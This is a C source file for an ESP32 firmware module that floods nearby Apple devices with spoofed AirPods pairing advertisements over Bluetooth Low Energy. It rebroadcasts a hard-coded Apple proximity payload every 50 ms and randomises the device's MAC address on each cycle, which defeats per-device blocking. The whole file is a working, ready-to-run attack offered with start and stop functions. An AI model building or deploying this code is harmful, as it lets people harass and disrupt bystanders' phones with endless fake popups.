#include "ble_spam.h"
#include "esp_log.h"
#include "esp_random.h"
#include "host/ble_hs.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"
#include <string.h>

static const char *TAG = "ble_spam";
static volatile bool s_running = false;
static TaskHandle_t s_spam_task = NULL;

/*
 * A typical Apple AirPods popup BLE advertisement payload.
 * Format: Length, Type, Company ID (Apple = 0x004C), Type(0x07), Length,
 * AirPods Data
 */
static const uint8_t s_apple_payload[] = {
    0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x01, 0x02, 0x20, 0x75, 0xAA,
    0x30, 0x01, 0x00, 0x00, 0x45, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66,
    0x77, 0x88, 0x99, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF};

static void ble_spam_task(void *pvParameters) {
  while (s_running) {
    struct ble_hs_adv_fields fields;
    memset(&fields, 0, sizeof(fields));

    /* We build raw ADV data and inject it into NimBLE */
    uint8_t adv_data[31];
    memcpy(adv_data, s_apple_payload, sizeof(s_apple_payload));

    /* Configure advertising parameters */
    struct ble_gap_adv_params adv_params;
    memset(&adv_params, 0, sizeof(adv_params));
    adv_params.conn_mode = BLE_GAP_CONN_MODE_NON;
    adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;

    /* Stop any existing advertisement before updating */
    ble_gap_adv_stop();

    /* Set custom MAC address randomly */
    uint8_t rnd_mac[6];
    esp_fill_random(rnd_mac, 6);
    rnd_mac[0] = (rnd_mac[0] & 0xFC) | 0x02; /* Locally administered, unicast */
    ble_hs_id_set_rnd(rnd_mac);

    /* Keep advertising the raw payload */
    ble_gap_adv_set_data(adv_data, sizeof(s_apple_payload));

    ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, NULL, BLE_HS_FOREVER, &adv_params,
                      NULL, NULL);

    vTaskDelay(pdMS_TO_TICKS(50)); // Fast broadcast rate
  }

  ble_gap_adv_stop();
  vTaskDelete(NULL);
}

esp_err_t ble_spam_init(void) {
  /* Assuming NimBLE is already initialized in main.c or ble_scanner.c */
  return ESP_OK;
}

esp_err_t ble_spam_start(void) {
  if (s_running)
    return ESP_OK;
  s_running = true;
  xTaskCreate(ble_spam_task, "ble_spam", 3072, NULL, 5, &s_spam_task);
  ESP_LOGI(TAG, "Bluetooth Apple Popup Spam started");
  return ESP_OK;
}

esp_err_t ble_spam_stop(void) {
  if (!s_running)
    return ESP_OK;
  s_running = false;
  /* The task will gracefully exit on the next loop */
  ESP_LOGI(TAG, "Bluetooth Apple Popup Spam stopped");
  return ESP_OK;
}

bool ble_spam_is_running(void) { return s_running; }
